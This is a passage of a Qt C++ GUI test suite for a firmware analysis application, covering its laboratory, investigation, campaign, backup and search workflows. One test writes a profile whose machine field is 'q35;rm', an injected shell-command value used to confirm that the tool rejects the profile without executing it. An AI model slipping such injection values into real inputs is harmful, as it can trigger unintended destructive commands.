        app_->setResearchBinaryTab(2);
        checkQml("binary workspace component evolution tab");
        app_->setResearchBinaryTab(3);
        checkQml("binary workspace dependency research tab");
        app_->setResearchBinaryTab(0);
        checkQml("binary workspace binary intelligence tab");
        // Optional local-AI context preparation uses the loaded binary research snapshot without any network request.
        app_->askAssistant(QStringLiteral("binary"));
        QVERIFY2(app_->assistantContextInfo().value(QStringLiteral("error")).toString().isEmpty(),
                 qPrintable(app_->assistantContextInfo().value(QStringLiteral("error")).toString()));
        QVERIFY(app_->assistantContextInfo().value(QStringLiteral("evidenceCount")).toInt() >= 1);
        QVERIFY(app_->assistantContextInfo().value(QStringLiteral("evidenceIds")).toStringList().contains(QStringLiteral("binary:research:candidates")));
        checkQml("binary assistant context preparation");
        app_->setCurrentPage(QStringLiteral("research"));
        checkQml("research page after binary workspace");

        // Verify and explicit removal semantics (source file remains).
        app_->researchVerifyFirmware(sha0);
        QVERIFY(app_->researchInfo().value(QStringLiteral("lastVerification")).toMap().value(QStringLiteral("ok")).toBool());
        app_->researchRemoveFirmware(sha1);
        QCOMPARE(app_->researchInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QCOMPARE(app_->researchFirmwares().size(), 3);
        QVERIFY(QFileInfo::exists(imageB));
    }

    void laboratoryWorkspaceWorkflow()
    {
        auto waitUntil = [](const std::function<bool()> &pred, int timeoutMs = 30000) {
            QElapsedTimer timer;
            timer.start();
            while (!pred() && timer.elapsed() < timeoutMs)
                QCoreApplication::processEvents(QEventLoop::AllEvents, 10);
            return pred();
        };
        const QString ws = temp_->filePath(QStringLiteral("gui-lab-workspace"));
        app_->setCurrentPage(QStringLiteral("laboratory"));
        checkQml("laboratory page empty");
        app_->labSetWorkspace(ws);
        QCOMPARE(app_->labWorkspace(), QDir(ws).absolutePath());
        app_->labRefreshTools();
        QVERIFY(waitUntil([&]() { return app_->labInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }, 30000));
        QCOMPARE(app_->labInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QVERIFY(!app_->labToolsInfo().isEmpty());
        QVERIFY(app_->labToolsInfo().contains(QStringLiteral("schema")));
        checkQml("laboratory tools loaded");
        // Loading a profile with invalid fields fails without executing anything.
        const QString badProfile = temp_->filePath(QStringLiteral("gui-bad-lab-profile.json"));
        QVERIFY(test::writeFile(badProfile, QByteArrayLiteral("{\"schema\":\"wrong\",\"machine\":\"q35;rm\"}")));
        QVERIFY(!app_->labLoadProfile(badProfile));
        QVERIFY(app_->labProfileInfo().value(QStringLiteral("ok")).toBool() == false);

        auto makeResult = [](const QString &id, const QString &phase, bool complete) {
            LabExperimentResult r;
            r.ok = complete;
            r.state = complete ? QStringLiteral("completed") : QStringLiteral("failed");
            r.experimentId = id;
            r.profileId = QStringLiteral("gui-lab-profile");
            r.profileName = QStringLiteral("GUI laboratory experiment");
            r.finishedAt = QStringLiteral("2026-12-19T00:00:02Z");
            r.durationMs = 1200;
            r.serialBytes = 512;
            r.firmwareCodeSha256 = QString(64, QLatin1Char('a'));
            r.applicationSha256 = QString(64, QLatin1Char('c'));
            r.applicationId = phase.isEmpty() ? QStringLiteral("lab-observer-reference") : QStringLiteral("lab-observer-instrumented");
            r.qemuVersion = QStringLiteral("10.2.1");
            r.expectedMarkers = {QStringLiteral("FSLAB:DONE:0")};
            r.markersFound = complete ? QStringList{QStringLiteral("FSLAB:DONE:0")} : QStringList{};
            r.markersMissing = complete ? QStringList{} : QStringList{QStringLiteral("FSLAB:DONE:0")};
            QByteArray raw = "FSLAB:APP:START:reference\r\n";
            if (!phase.isEmpty())
                raw += "FSLAB:PHASE:" + phase.toUtf8() + "\r\n";
            raw += "FSLAB:PROTOCOL:SERIAL_IO\r\n";
            raw += "FSLAB:MEM:0:7:conventional_memory:1000:10:f\r\nFSLAB:MEM:SUMMARY:1:48:1:10\r\n";
            raw += "FSLAB:ACPI:TABLE:0:FACP:9000:244:3:1:414d4420:414d442020202020:2\r\n";
            raw += "FSLAB:SMBIOS:ENTRY:2.8:12000:399\r\nFSLAB:SMBIOS:STRUCT:0:1:256:27:QEMU|Standard PC\r\n";
            raw += complete ? "FSLAB:EVENT:LAB_PROBE:observer\r\nFSLAB:DONE:0\r\n" : "FSLAB:WARN:marker-missing\r\n";
            r.trace = parseLabSerialTrace(raw);
            r.qmpEvents = {LabQmpEvent{QStringLiteral("2026-12-19T00:00:01Z"), 15, QStringLiteral("RTC_CHANGE"), QJsonObject{{QStringLiteral("offset"), 5}}, {}, false, {}}};
            r.nvramBefore = LabNvramStore{};
            r.nvramBefore.ok = true;
            r.nvramBefore.sha256 = QString(64, QLatin1Char('0'));
            r.nvramAfter = LabNvramStore{};
            r.nvramAfter.ok = true;
            r.nvramAfter.sha256 = QString(64, QLatin1Char('d'));
            LabNvramVariable v;
            v.name = QStringLiteral("BootOrder");
            v.guid = QStringLiteral("8BE4DF61-93CA-11D2-AA0D-00E098032B8C");
            v.dataLength = 4;
            v.dataSha256 = QString(64, QLatin1Char('9'));
            r.nvramAfter.variables = {v};
            r.nvramDiff = compareLabNvramStores(r.nvramBefore, r.nvramAfter);
            return r;
        };
        const QString r1 = temp_->filePath(QStringLiteral("gui-lab-r1.json"));
        const QString r2 = temp_->filePath(QStringLiteral("gui-lab-r2.json"));
        QString err;
        QVERIFY(saveLabExperimentResultFile(r1, makeResult(QStringLiteral("gui-exp-ref"), {}, true), &err));
        QVERIFY(saveLabExperimentResultFile(r2, makeResult(QStringLiteral("gui-exp-inst"), QStringLiteral("done"), true), &err));
        QVERIFY(app_->labLoadResult(r1));
        QVERIFY(app_->labConsoleLines().size() >= 5);
        QVERIFY(app_->labTimelineEvents().size() >= 4);
        QVERIFY(app_->labAcpiRows().size() == 1);
        QVERIFY(app_->labSmbiosRows().size() == 1);
        QVERIFY(app_->labMemoryRows().size() == 1);
        QVERIFY(app_->labNvramRows().size() == 1);
        QVERIFY(app_->labQmpEvents().size() == 1);
        checkQml("laboratory observations loaded");
        // Optional local AI context can be prepared from laboratory evidence without any open image.
        app_->askAssistant(QStringLiteral("laboratory"));
        QCOMPARE(app_->assistantContextInfo().value(QStringLiteral("scopeKey")).toString(), QStringLiteral("laboratory"));
        QVERIFY(app_->assistantContextInfo().value(QStringLiteral("evidenceCount")).toInt() >= 1);
        QVERIFY(app_->assistantContextInfo().value(QStringLiteral("error")).toString().isEmpty());
        app_->setCurrentPage(QStringLiteral("laboratory"));
        checkQml("laboratory page after assistant context preparation");
        app_->labCompareResults(r1, r2);
        QVERIFY(waitUntil([&]() { return app_->labInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }));
        QCOMPARE(app_->labInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QVERIFY(app_->labComparisonInfo().value(QStringLiteral("ok")).toBool());
        QVERIFY(app_->labComparisonInfo().value(QStringLiteral("markersAdded")).toList().contains(QStringLiteral("FSLAB:PHASE:done")));
        QVERIFY(app_->labComparisonInfo().value(QStringLiteral("nvramDiff")).toMap().value(QStringLiteral("ok")).toBool());
        checkQml("laboratory comparison loaded");
        const QString staticFixture = QStringLiteral(FIRMWARESCOPE_TEST_FIXTURE_DIR) + QStringLiteral("/embedded/fixture.sqfs");
        app_->labCorrelateRuntime(staticFixture, r1);
        QVERIFY(waitUntil([&]() { return app_->labInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }, 60000));
        QVERIFY(app_->labCorrelationInfo().value(QStringLiteral("ok")).toBool());
        QVERIFY(!app_->labCorrelationInfo().value(QStringLiteral("firmwareSha256")).toString().isEmpty());
        const QString obsOut = temp_->filePath(QStringLiteral("gui-lab-observation.json"));
        app_->labExportObservation(r1, obsOut, false);
        QVERIFY(QFileInfo::exists(obsOut));
        const QString dossierOut = temp_->filePath(QStringLiteral("gui-lab-dossier.json"));
        app_->labExportDossier(r1, r2, QString(), dossierOut, QStringLiteral("GUI laboratory dossier"), QStringLiteral("Controlled GUI lab workflow note"), false);
        QVERIFY(waitUntil([&]() { return app_->labInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }, 60000));
        QCOMPARE(app_->labInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QVERIFY(app_->labDossierInfo().value(QStringLiteral("ok")).toBool());
        QCOMPARE(app_->labDossierInfo().value(QStringLiteral("experimentCount")).toInt(), 2);
        QVERIFY(app_->labDossierInfo().value(QStringLiteral("containsFirmwareBytes")).toBool() == false);
        app_->labInspectDossier(dossierOut);
        QVERIFY(app_->labDossierInfo().value(QStringLiteral("ok")).toBool());
        const QString corpusDir = temp_->filePath(QStringLiteral("gui-lab-corpus"));
        CorpusIndex idx;
        QVERIFY(idx.createNew(corpusDir, &err));
        idx.close();
        app_->labIndexResultToCorpus(r1, corpusDir);
        CorpusIndex verify;
        QVERIFY(verify.open(corpusDir, &err));
        QVERIFY(verify.labRecords({}, {}, 50, 0, &err).size() >= 5);
        app_->labRecoverWorkspace();
        app_->labPauseExperiment();
        app_->labResumeExperiment();
        app_->labCancel();
        checkQml("laboratory page final");
    }

    void investigationWorkspaceAndCampaignWorkflow()
    {
        auto waitUntil = [](const std::function<bool()> &pred, int timeoutMs = 30000) {
            QElapsedTimer timer;
            timer.start();
            while (!pred() && timer.elapsed() < timeoutMs)
                QCoreApplication::processEvents(QEventLoop::AllEvents, 10);
            return pred();
        };
        auto waitIdle = [&]() {
            return waitUntil([&]() {
                const QString st = app_->investigationInfo().value(QStringLiteral("state")).toString();
                return st != QStringLiteral("running");
            },
                             30000);
        };
        const QString corpusDir = temp_->filePath(QStringLiteral("gui-investigation-corpus"));
        QString err;
        {
            CorpusIndex idx;
            QVERIFY(idx.createNew(corpusDir, &err));
            idx.close();
        }
        app_->investigationSetCorpus(corpusDir);
        QVERIFY(waitIdle());
        QCOMPARE(app_->investigationInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QVERIFY(app_->investigationCreateCase(QStringLiteral("gui-case-1"), QStringLiteral("GUI forensic case"),
                                              QStringLiteral("Synthetic GUI workflow case"), QStringLiteral("active"),
                                              {QString(64, QLatin1Char('a'))}, {QStringLiteral("SECRET-GUI-NOTE")}));
        QVERIFY(waitUntil([&]() {
            return app_->investigationCaseInfo().value(QStringLiteral("case")).toMap().value(QStringLiteral("id")).toString() == QStringLiteral("gui-case-1") && app_->investigationInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running");
        }));
        QCOMPARE(app_->investigationInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        app_->setCurrentPage(QStringLiteral("investigation"));
        checkQml("investigation page empty/created case");

        const QString hwFixture = QStringLiteral(FIRMWARESCOPE_TEST_FIXTURE_DIR) + QStringLiteral("/interop/hardware_observation.json");
        const QString virtFixture = QStringLiteral(FIRMWARESCOPE_TEST_FIXTURE_DIR) + QStringLiteral("/interop/virtual_laboratory_observation.json");
        app_->investigationImportObservation(hwFixture);
        QVERIFY(waitUntil([&]() { return app_->investigationObservations().size() == 1 && app_->investigationInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }));
        QCOMPARE(app_->investigationInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        const QString hwSha = app_->investigationObservations().first().toMap().value(QStringLiteral("sha256")).toString();
        QCOMPARE(hwSha.size(), 64);
        app_->investigationImportObservation(hwFixture); // deduplicated
        QVERIFY(waitUntil([&]() { return app_->investigationInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }));
        QCOMPARE(app_->investigationObservations().size(), 1);
        app_->investigationImportObservation(virtFixture);
        QVERIFY(waitUntil([&]() { return app_->investigationObservations().size() == 2 && app_->investigationInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }));

        QVERIFY(app_->investigationAddEvidence(QStringLiteral("ev-obs"), QStringLiteral("platform_inventory"), QStringLiteral("synthetic_fixture"),
                                               QStringLiteral("Synthetic hardware observation"), hwSha, QStringLiteral("observation:") + hwSha, QStringLiteral("available")));
        QVERIFY(waitUntil([&]() { return app_->investigationCaseInfo().value(QStringLiteral("evidence")).toList().size() == 1 && app_->investigationInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }));
        QVERIFY(app_->investigationAddHypothesis(QStringLiteral("hyp-gui"), QStringLiteral("GUI hypothesis"),
                                                 QStringLiteral("A synthetic observation may correlate with a revision; causation is unproven.")));
        QVERIFY(waitUntil([&]() { return app_->investigationCaseInfo().value(QStringLiteral("hypotheses")).toList().size() == 1 && app_->investigationInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }));
        QVERIFY(app_->investigationAddFinding(QStringLiteral("find-gui"), QStringLiteral("hyp-gui"), QStringLiteral("GUI finding"),
                                              QStringLiteral("Observed domains differ; no cause established."), QStringLiteral("analyst_authored")));
        QVERIFY(waitUntil([&]() { return app_->investigationCaseInfo().value(QStringLiteral("findings")).toList().size() == 1 && app_->investigationInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }));
        QVERIFY(app_->investigationLinkEvidence(QStringLiteral("hypothesis"), QStringLiteral("hyp-gui"), QStringLiteral("ev-obs"),
                                                QStringLiteral("supporting"), QStringLiteral("Synthetic support link")));
        QVERIFY(waitUntil([&]() { return app_->investigationCaseInfo().value(QStringLiteral("evidenceLinks")).toList().size() == 1 && app_->investigationInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }));
        checkQml("investigation case with evidence/hypotheses/findings");

        app_->investigationComparePlatform(QStringLiteral("observation-sha:") + hwSha, QStringLiteral("observation:") + virtFixture);
        QVERIFY(waitUntil([&]() { return app_->investigationComparisonInfo().value(QStringLiteral("ok")).toBool() && app_->investigationInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }));
        QCOMPARE(app_->investigationInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QVERIFY(app_->investigationComparisonInfo().value(QStringLiteral("summary")).toMap().contains(QStringLiteral("domainRelation")));
        checkQml("investigation platform comparison");

        const QString semanticPath = temp_->filePath(QStringLiteral("gui-semantic-comparison.json"));
        {
            QJsonObject semantic{{QStringLiteral("schema"), QStringLiteral("firmwarescope.semantic-comparison.v1")}, {QStringLiteral("ok"), true}, {QStringLiteral("entries"), QJsonArray{QJsonObject{{QStringLiteral("componentId"), QStringLiteral("c1")}, {QStringLiteral("layer"), QStringLiteral("ffs_file")}, {QStringLiteral("name"), QStringLiteral("PlatformPei")}, {QStringLiteral("changeClass"), QStringLiteral("modified")}, {QStringLiteral("confidence"), QStringLiteral("probable")}}}}, {QStringLiteral("acpiTables"), QJsonArray{QJsonObject{{QStringLiteral("signature"), QStringLiteral("FACP")}, {QStringLiteral("oemTableId"), QStringLiteral("TEST")}, {QStringLiteral("change"), QStringLiteral("modified_payload")}, {QStringLiteral("oldLength"), 244}, {QStringLiteral("newLength"), 244}, {QStringLiteral("methodsAdded"), QJsonArray{QStringLiteral("_STA")}}, {QStringLiteral("methodsRemoved"), QJsonArray{}}}}}};
            QVERIFY(test::writeFile(semanticPath, QJsonDocument(semantic).toJson(QJsonDocument::Indented)));
        }
        app_->investigationBuildImpact(semanticPath);
        QVERIFY(waitUntil([&]() { return app_->investigationImpactInfo().value(QStringLiteral("ok")).toBool() && app_->investigationInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }));
        QVERIFY(app_->investigationImpactInfo().value(QStringLiteral("totalRows")).toInt() >= 2);
        checkQml("investigation change impact");

        const QString reportPath = temp_->filePath(QStringLiteral("gui-case-report.md"));
        app_->investigationGenerateReport(QStringLiteral("gui-case-1"), QStringLiteral("markdown"), reportPath, false);
        QVERIFY(waitUntil([&]() { return app_->investigationReportInfo().value(QStringLiteral("ok")).toBool() && app_->investigationInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }));
        QVERIFY(QFileInfo::exists(reportPath));
        QByteArray reportBytes;
        QVERIFY(labReadRegularFile(reportPath, 8 * 1024 * 1024, reportBytes, &err));
        QVERIFY(reportBytes.contains("Limitations"));
        QVERIFY(reportBytes.contains("Supporting evidence"));
        checkQml("investigation report generated");

        const QString bundlePath = temp_->filePath(QStringLiteral("gui-case-bundle.json"));
        app_->investigationExportBundle(QStringLiteral("gui-case-1"), bundlePath, QStringLiteral("GUI synthetic bundle"), true, true, QString(), QString(), false);
        QVERIFY(waitUntil([&]() { return QFileInfo::exists(bundlePath) && app_->investigationInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running") && !app_->investigationVerificationInfo().isEmpty(); }, 30000));
        QVERIFY(app_->investigationVerificationInfo().value(QStringLiteral("verification")).toMap().value(QStringLiteral("integrityVerified")).toBool());
        QVERIFY(app_->investigationVerificationInfo().value(QStringLiteral("redacted")).toBool());
        QByteArray bundleBytes;
        QVERIFY(labReadRegularFile(bundlePath, 64 * 1024 * 1024, bundleBytes, &err));
        QVERIFY(!bundleBytes.contains("SECRET-GUI-NOTE"));
        QVERIFY(bundleBytes.contains("[REDACTED:analyst_note]"));
        app_->investigationVerifyBundle(bundlePath, QString());
        QVERIFY(waitUntil([&]() { return app_->investigationVerificationInfo().value(QStringLiteral("bundleId")).toString().length() > 0 && app_->investigationInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }));
        QCOMPARE(app_->investigationInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QVERIFY(app_->investigationVerificationInfo().value(QStringLiteral("ok")).toBool());
        checkQml("investigation bundle verified");

        app_->setAiContextBudget(4096);
        app_->askAssistant(QStringLiteral("investigation"));
        QCOMPARE(app_->assistantContextInfo().value(QStringLiteral("scopeKey")).toString(), QStringLiteral("investigation"));
        QVERIFY2(app_->assistantContextInfo().value(QStringLiteral("evidenceCount")).toInt() >= 4, qPrintable(QStringLiteral("count=%1 error=%2").arg(app_->assistantContextInfo().value(QStringLiteral("evidenceCount")).toInt()).arg(app_->assistantContextInfo().value(QStringLiteral("error")).toString())));
        QVERIFY(app_->assistantContextInfo().value(QStringLiteral("error")).toString().isEmpty());
        checkQml("assistant investigation scope");
        app_->setCurrentPage(QStringLiteral("investigation"));
        checkQml("investigation page final");

        // Campaign workspace creation and dry-run planning through the GUI controller.
        const QString labWs = temp_->filePath(QStringLiteral("gui-campaign-workspace"));
        app_->labSetWorkspace(labWs);
        LabExperimentProfile profile;
        profile.id = QStringLiteral("gui-campaign-profile");
        profile.name = QStringLiteral("GUI campaign profile");
        profile.firmwareCodePath = QStringLiteral("/nonexistent/gui-code.fd");
        profile.firmwareVarsPath = QStringLiteral("/nonexistent/gui-vars.fd");
        profile.firmwareCodeSha256 = QString(64, QLatin1Char('a'));
        profile.firmwareVarsSha256 = QString(64, QLatin1Char('b'));
        profile.firmwareTrustClass = QStringLiteral("trusted_system_ovmf");
        profile.applicationPath = QStringLiteral("/nonexistent/gui-app.efi");
        profile.applicationSha256 = QString(64, QLatin1Char('c'));
        profile.applicationId = QStringLiteral("lab-observer-reference");
        const QString profilePath = temp_->filePath(QStringLiteral("gui-campaign-profile.json"));
        QVERIFY(saveLabExperimentProfileFile(profilePath, profile, false, &err));
        app_->setCurrentPage(QStringLiteral("laboratory"));
        QVERIFY(app_->labCreateCampaign(profilePath, QStringLiteral("gui-camp"), QStringLiteral("GUI campaign"),
                                        QStringLiteral("reference:reference:1:256:1;instrumented:instrumented:1:256:1"),
                                        1, 1024, 60000, true, false));
        const QString campDir = labWs + QStringLiteral("/campaigns/gui-camp");
        QVERIFY(QFileInfo::exists(campDir + QStringLiteral("/campaign-manifest.json")));
        QCOMPARE(app_->labCampaignInfo().value(QStringLiteral("campaignId")).toString(), QStringLiteral("gui-camp"));
        checkQml("laboratory campaign created");
        app_->labRunCampaign(campDir, 1, false, true, QString());
        QVERIFY(waitUntil([&]() { return app_->labCampaignInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running") && app_->labCampaignInfo().value(QStringLiteral("state")).toString().length() > 0; }, 30000));
        QCOMPARE(app_->labCampaignInfo().value(QStringLiteral("state")).toString(), QStringLiteral("planned"));
        QCOMPARE(app_->labCampaignItems().size(), 2);
        checkQml("laboratory campaign planned");
        app_->labReconcileCampaign(campDir);
        QVERIFY(waitUntil([&]() { return app_->labCampaignInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }));
        checkQml("laboratory campaign final");
    }

    void workspaceBackupSearchOnboardingAndTemplatesWorkflow()
    {
        auto waitUntil = [](const std::function<bool()> &pred, int timeoutMs = 30000) {
            QElapsedTimer timer;
            timer.start();
            while (!pred() && timer.elapsed() < timeoutMs)
                QCoreApplication::processEvents(QEventLoop::AllEvents, 10);
            return pred();
        };
        // First-run reset and synthetic demo creation are explicit and safe.
        app_->resetOnboarding();
        QVERIFY(app_->onboardingRequired());
        app_->setCurrentPage(QStringLiteral("overview"));
        checkQml("onboarding overlay visible");
        const QString demoDir = temp_->filePath(QStringLiteral("gui-synthetic-demo"));
        const QVariantMap demo = app_->onboardingCreateDemoAtPath(demoDir);
        const bool demoOk = demo.value(QStringLiteral("ok")).toBool();
        const QString demoError = demo.value(QStringLiteral("error")).toString();
        QVERIFY2(demoOk, qPrintable(demoError));
        const QString demoProject = demo.value(QStringLiteral("projectPath")).toString();
        const QString demoFirmware = demo.value(QStringLiteral("firmwarePath")).toString();
        const QString demoCorpus = demo.value(QStringLiteral("corpusDir")).toString();
        QVERIFY(demo.value(QStringLiteral("synthetic")).toBool());
        QVERIFY(QFileInfo::exists(demoProject));
        QVERIFY(QFileInfo::exists(demoFirmware));
        QVERIFY(QFileInfo::exists(demoCorpus));
        QVERIFY(app_->openProjectAtPath(demoProject));
        QVERIFY(!app_->onboardingRequired());
        QVERIFY(waitUntil([&]() { return app_->imageCount() >= 1 && app_->activeDocument() != nullptr; }, 30000));
        QVERIFY(waitUntil([&]() { return app_->investigationInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }, 30000));
        checkQml("synthetic demo workspace opened");

        // Unified global search over project and corpus metadata with bounded background job.
        app_->performGlobalSearch(QStringLiteral("Synthetic"), QStringLiteral("all"), 0);
        QVERIFY(waitUntil([&]() {
            const QString st = app_->globalSearchInfo().value(QStringLiteral("state")).toString();
            return st == QStringLiteral("done") || st == QStringLiteral("failed") || st == QStringLiteral("cancelled");
        },
                          30000));
        QCOMPARE(app_->globalSearchInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QVERIFY2(app_->globalSearchResults().size() >= 1, "global search returned no results for synthetic demo metadata");
        bool sawObservationOrCase = false;
        for (const QVariant &v : app_->globalSearchResults()) {
            const QVariantMap r = v.toMap();
            if (r.value(QStringLiteral("category")).toString() == QStringLiteral("observation_reference") || r.value(QStringLiteral("category")).toString() == QStringLiteral("investigation_case"))
                sawObservationOrCase = true;
            QVERIFY(r.contains(QStringLiteral("matchType")));
        }
        QVERIFY(sawObservationOrCase);
        app_->openGlobalSearchResult(0);
        checkQml("global search result opening");

        // Template-seeded case contains guidance only; no fabricated evidence/findings.
        app_->investigationSetCorpus(demo.value(QStringLiteral("corpusDir")).toString());
        QVERIFY(waitUntil([&]() { return app_->investigationInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }, 30000));
        QVERIFY(app_->investigationCreateCaseWithTemplate(QStringLiteral("gui-template-case"), QStringLiteral("GUI template case"), QString(),
                                                          QStringLiteral("open"), {demo.value(QStringLiteral("firmwareSha256")).toString()}, {}, QStringLiteral("firmware-revision-review")));
        QVERIFY(waitUntil([&]() { return app_->investigationCaseInfo().value(QStringLiteral("case")).toMap().value(QStringLiteral("id")).toString() == QStringLiteral("gui-template-case") && app_->investigationInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }, 30000));
        const QVariantMap caseMeta = app_->investigationCaseInfo().value(QStringLiteral("case")).toMap().value(QStringLiteral("metadata")).toMap();
        QCOMPARE(caseMeta.value(QStringLiteral("templateId")).toString(), QStringLiteral("firmware-revision-review"));
        QVERIFY(caseMeta.value(QStringLiteral("templateChecklist")).toList().size() >= 3);
        QVERIFY(app_->investigationCaseInfo().value(QStringLiteral("hypotheses")).toList().isEmpty());
        QVERIFY(app_->investigationCaseInfo().value(QStringLiteral("findings")).toList().isEmpty());
        app_->setCurrentPage(QStringLiteral("investigation"));
        checkQml("investigation template case");
        QVERIFY(!app_->investigationTemplates().isEmpty());

        // Back/forward workspace navigation history.
        app_->setCurrentPage(QStringLiteral("overview"));
        app_->setCurrentPage(QStringLiteral("reports"));
        QVERIFY(app_->canNavigateBack());
        app_->navigateBack();
        QCOMPARE(app_->currentPage(), QStringLiteral("overview"));
        QVERIFY(app_->canNavigateForward());
        app_->navigateForward();
        QCOMPARE(app_->currentPage(), QStringLiteral("reports"));
        checkQml("navigation back forward");

        // Workspace health, metadata-only backup, verification and restore into separate location.
        app_->workspaceInspectHealth(false);
        QVERIFY(waitUntil([&]() { return app_->workspaceInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }, 30000));
        QCOMPARE(app_->workspaceInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QCOMPARE(app_->workspaceInfo().value(QStringLiteral("healthy")).toBool(), true);
        checkQml("workspace health");
        const QString backupDir = temp_->filePath(QStringLiteral("gui-workspace-backup"));
        app_->workspaceBackupToPath(backupDir, true, true);
        QVERIFY(waitUntil([&]() { return app_->workspaceInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }, 30000));
        QVERIFY2(app_->workspaceInfo().value(QStringLiteral("state")).toString() == QStringLiteral("done"),
                 qPrintable(app_->workspaceInfo().value(QStringLiteral("message")).toString()));
        QVERIFY(QFileInfo::exists(backupDir + QStringLiteral("/manifest.json")));
        QCOMPARE(app_->workspaceInfo().value(QStringLiteral("metadataOnly")).toBool(), true);
        checkQml("workspace backup");
        app_->workspaceVerifyBackup(backupDir);
        QVERIFY(waitUntil([&]() { return app_->workspaceInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }, 30000));
        QCOMPARE(app_->workspaceInfo().value(QStringLiteral("state")).toString(), QStringLiteral("done"));
        QCOMPARE(app_->workspaceInfo().value(QStringLiteral("valid")).toBool(), true);
        checkQml("workspace backup verified");
        const QString restoredDir = temp_->filePath(QStringLiteral("gui-workspace-restored"));
        app_->workspaceRestoreBackup(backupDir, restoredDir);
        QVERIFY(waitUntil([&]() { return app_->workspaceInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }, 30000));
        QVERIFY2(app_->workspaceInfo().value(QStringLiteral("state")).toString() == QStringLiteral("done"),
                 qPrintable(app_->workspaceInfo().value(QStringLiteral("message")).toString()));
        const QString restoredProject = app_->workspaceInfo().value(QStringLiteral("restoredProjectPath")).toString();
        QVERIFY(QFileInfo::exists(restoredProject));
        QVERIFY(QFileInfo::exists(restoredDir + QStringLiteral("/corpus/corpus.sqlite")));
        QVERIFY(QFileInfo::exists(restoredDir + QStringLiteral("/settings.json")));
        QVERIFY(app_->openProjectAtPath(restoredProject));
        checkQml("workspace restored project opened");

        app_->resetOnboarding();
        QVERIFY(app_->onboardingRequired());
        app_->completeOnboarding();
        QVERIFY(!app_->onboardingRequired());
        app_->setCurrentPage(QStringLiteral("settings"));
        checkQml("settings final");
    }

    void embeddedResearchWorkspaceEmptyAndWithFixture()
    {
        const QString sfPath = QStringLiteral(FIRMWARESCOPE_TEST_FIXTURE_DIR) + QStringLiteral("/embedded/fixture.sqfs");
        QVERIFY(test::writeFile(temp_->filePath(QStringLiteral("layout-gui.sqfs")), [&]() {
            QFile f(sfPath);
            if (!f.open(QIODevice::ReadOnly))
                return QByteArray();
            return f.readAll();
        }()));
        const QString path = temp_->filePath(QStringLiteral("layout-gui.sqfs"));
        gQmlWarnings.clear();
        const int before = app_->imageCount();
        QVERIFY(app_->openImagePath(path));
        QTRY_VERIFY_WITH_TIMEOUT(app_->imageCount() == before + 1 && app_->activeDocument() != nullptr, 10000);
        ImageDocument *doc = app_->activeDocument();
        QVERIFY(doc != nullptr);
        QVERIFY(doc->path_ == path || doc->name_ == QStringLiteral("layout-gui.sqfs"));
        app_->setCurrentPage(QStringLiteral("layout"));
        QTRY_VERIFY_WITH_TIMEOUT(doc->researchState_ == QStringLiteral("done") && app_->researchWorkspaceInfo().value(QStringLiteral("state")).toString() == QStringLiteral("done"), 20000);
        QVERIFY(app_->researchWorkspaceInfo().value(QStringLiteral("artifactCount")).toInt() >= 5);
        QVERIFY(app_->researchWorkspaceInfo().value(QStringLiteral("rangeCount")).toInt() >= 1);
        QVERIFY(app_->researchArtifactModel()->rowCount() >= 5);
        QVERIFY(app_->researchRangeModel()->rowCount() >= 1);
        auto *execModel = qobject_cast<RecordListModel *>(app_->researchExecutableModel());
        QVERIFY(execModel != nullptr);
        QVERIFY(execModel->rowCount() >= 1);
        QVERIFY(execModel->recordAt(0).value(QStringLiteral("arch")).toString().contains(QStringLiteral("x86")));
        checkQml("layout research workspace with SquashFS fixture");
        // Click tabs in the rendered page by setting activeTab through the root object if present.
        QQuickWindow *win = qobject_cast<QQuickWindow *>(engine_->rootObjects().first());
        QVERIFY(win != nullptr);
        app_->navigateEmbeddedNodeToHex(0);
        app_->setCurrentPage(QStringLiteral("embedded"));
        QTRY_VERIFY_WITH_TIMEOUT(doc->embeddedState_ == QStringLiteral("done") || doc->embeddedState_ == QStringLiteral("failed"), 20000);
        checkQml("embedded tree still works after research workspace");
    }

    void developmentStudioWorkflow()
    {
        auto waitUntil = [](const std::function<bool()> &pred, int timeoutMs = 30000) {
            QElapsedTimer timer;
            timer.start();
            while (!pred() && timer.elapsed() < timeoutMs)
                QCoreApplication::processEvents(QEventLoop::AllEvents, 10);
            return pred();
        };
        auto devIdle = [&]() {
            return waitUntil([&]() { return app_->devInfo().value(QStringLiteral("state")).toString() != QStringLiteral("running"); }, 30000);
        };

